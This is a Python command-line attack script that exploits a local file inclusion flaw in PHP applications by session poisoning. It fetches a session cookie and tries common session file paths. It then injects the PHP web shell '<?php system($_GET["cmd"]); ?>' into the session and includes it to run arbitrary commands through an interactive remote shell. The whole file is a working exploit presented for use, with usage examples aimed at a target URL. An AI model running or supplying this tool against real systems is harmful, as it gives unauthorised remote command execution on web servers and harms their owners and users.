#!/usr/bin/env python3

import requests
import sys
import argparse
import urllib.parse
from bs4 import BeautifulSoup
import re

class SessionPoisoner:
    def __init__(self, target_url, param="language"):
        self.target_url = target_url
        self.param = param
        self.session = requests.Session()
        self.session_id = None
        self.session_file_path = None
        
        # Common session file paths for different systems
        self.session_paths = [
            "/var/lib/php/sessions/sess_{session_id}",
            "/var/lib/php5/sessions/sess_{session_id}",
            "/var/lib/php7/sessions/sess_{session_id}",
            "/var/lib/php8/sessions/sess_{session_id}",
            "/tmp/sess_{session_id}",
            "/var/tmp/sess_{session_id}",
            "C:\\Windows\\Temp\\sess_{session_id}",
            "/tmp/sessions/sess_{session_id}"
        ]
    
    def get_session_id(self):
        """Get or create a session and extract PHPSESSID"""
        print("[*] Getting session ID...")
        response = self.session.get(self.target_url)
        
        if 'PHPSESSID' in self.session.cookies:
            self.session_id = self.session.cookies['PHPSESSID']
            print(f"[+] Session ID: {self.session_id}")
            return True
        else:
            print("[-] Could not get PHPSESSID cookie")
            return False
    
    def test_lfi(self):
        """Test if the parameter is vulnerable to LFI"""
        print("[*] Testing LFI vulnerability...")
        test_payload = "session_poisoning_test"
        test_url = f"{self.target_url}?{self.param}={test_payload}"
        
        response = self.session.get(test_url)
        
        if response.status_code == 200:
            print("[+] Target responded to test payload")
            return True
        else:
            print(f"[-] Target returned status code: {response.status_code}")
            return False
    
    def find_session_file(self):
        """Try to locate the session file"""
        print("[*] Searching for session file location...")
        
        for path_template in self.session_paths:
            session_path = path_template.format(session_id=self.session_id)
            test_url = f"{self.target_url}?{self.param}={session_path}"
            
            print(f"[*] Trying: {session_path}")
            response = self.session.get(test_url)
            
            # Check if we got session data back (look for session content patterns)
            if ("session_poisoning_test" in response.text or 
                "language|s:" in response.text or 
                (response.status_code == 200 and len(response.text) > 100)):
                print(f"[+] Found session file at: {session_path}")
                self.session_file_path = session_path
                return True
        
        print("[-] Could not locate session file")
        return False
    
    def poison_session(self):
        """Poison the session with PHP web shell"""
        # PHP web shell payload
        php_payload = '<?php system($_GET["cmd"]); ?>'
        encoded_payload = urllib.parse.quote(php_payload)
        
        poison_url = f"{self.target_url}?{self.param}={encoded_payload}"
        response = self.session.get(poison_url)
        
        return response.status_code == 200
    
    def execute_command(self, command):
        """Execute a command via the poisoned session"""
        print(f"[*] Executing: {command}")
        
        # Re-poison the session (required before each command)
        if not self.poison_session():
            print("[-] Failed to poison session")
            return None
        
        # Execute the command
        encoded_cmd = urllib.parse.quote(command)
        exec_url = f"{self.target_url}?{self.param}={self.session_file_path}&cmd={encoded_cmd}"
        
        response = self.session.get(exec_url)
        
        # Try to extract command output using BeautifulSoup
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # Remove script and style elements
        for script in soup(["script", "style"]):
            script.decompose()
        
        # Get text and try to extract command output
        text = soup.get_text()
        
        # Simple extraction - look for output after common patterns
        # This might need adjustment based on the target
        lines = text.split('\n')
        output_lines = []
        capture = False
        
        for line in lines:
            # Skip empty lines and common HTML artifacts
            line = line.strip()
            if line and not line.startswith('<!') and not line.startswith('<'):
                output_lines.append(line)
        
        return '\n'.join(output_lines) if output_lines else response.text
    
    def interactive_shell(self):
        """Provide an interactive shell"""
        print("\n" + "="*60)
        print("[+] Starting interactive shell")
        print("[*] Type 'exit' or 'quit' to quit")
        print("[!] Session is re-poisoned before each command")
        print("="*60 + "\n")
        
        while True:
            try:
                cmd = input("\033[1;32m$\033[0m ")
                
                if cmd.lower() in ['exit', 'quit']:
                    print("[*] Exiting...")
                    break
                
                if not cmd.strip():
                    continue
                
                output = self.execute_command(cmd)
                if output:
                    print(output)
                print()
                
            except KeyboardInterrupt:
                print("\n[!] Interrupted")
                break
            except Exception as e:
                print(f"[-] Error: {e}")
    
    def run(self, command=None):
        """Main execution flow"""
        print("\n" + "="*60)
        print("    PHP Session Poisoning Attack Script")
        print("="*60)
        print(f"[*] Target: {self.target_url}")
        print(f"[*] Parameter: {self.param}\n")
        
        # Step 1: Get session ID (if not already provided)
        if not self.session_id:
            if not self.get_session_id():
                return False
        else:
            print(f"[*] Using provided session ID: {self.session_id}")
        
        # Step 2: Test LFI
        if not self.test_lfi():
            print("[-] Target does not appear to be vulnerable")
            return False
        
        # Step 3: Find session file (if not already provided)
        if not self.session_file_path:
            if not self.find_session_file():
                return False
        else:
            print(f"[*] Using provided session file path: {self.session_file_path}")
        
        # Step 4: Initial poisoning test
        print("[*] Testing session poisoning...")
        if not self.poison_session():
            print("[-] Failed to poison session")
            return False
        print("[+] Session poisoned successfully")
        
        # Step 5: Execute command or start interactive shell
        if command:
            print(f"\n[*] Executing single command: {command}")
            output = self.execute_command(command)
            print("\n[+] Command output:")
            print("-" * 60)
            print(output)
            print("-" * 60)
        else:
            self.interactive_shell()
        
        return True


def main():
    parser = argparse.ArgumentParser(
        description='PHP Session Poisoning LFI Attack Script',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Interactive mode (automatic session detection)
  python3 session_poison.py -u http://target.com/index.php
  
  # Execute single command
  python3 session_poison.py -u http://target.com/index.php -c "ls -la"
  
  # With custom parameter name
  python3 session_poison.py -u http://target.com/index.php -p page -c "id"
  
  # With known session ID and file path
  python3 session_poison.py -u http://target.com/index.php -s abc123 -f /var/lib/php/sessions/sess_abc123
        '''
    )
    
    parser.add_argument('-u', '--url', required=True, 
                       help='Target URL (e.g., http://target.com/index.php)')
    parser.add_argument('-p', '--param', default='language', 
                       help='Vulnerable parameter name (default: language)')
    parser.add_argument('-c', '--command', 
                       help='Single command to execute (default: interactive mode)')
    parser.add_argument('-s', '--session-id', 
                       help='Provide existing PHPSESSID (optional)')
    parser.add_argument('-f', '--session-file', 
                       help='Provide session file path if known (optional)')
    
    args = parser.parse_args()
    
    # Create poisoner instance
    poisoner = SessionPoisoner(args.url, args.param)
    
    # If session ID provided, use it
    if args.session_id:
        poisoner.session_id = args.session_id
        poisoner.session.cookies.set('PHPSESSID', args.session_id)
    
    # If session file path provided, use it
    if args.session_file:
        poisoner.session_file_path = args.session_file
    
    # Run the attack
    try:
        poisoner.run(args.command)
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(f"\n[-] Error: {e}")
        sys.exit(1)


if __name__ == "__main__":
    main()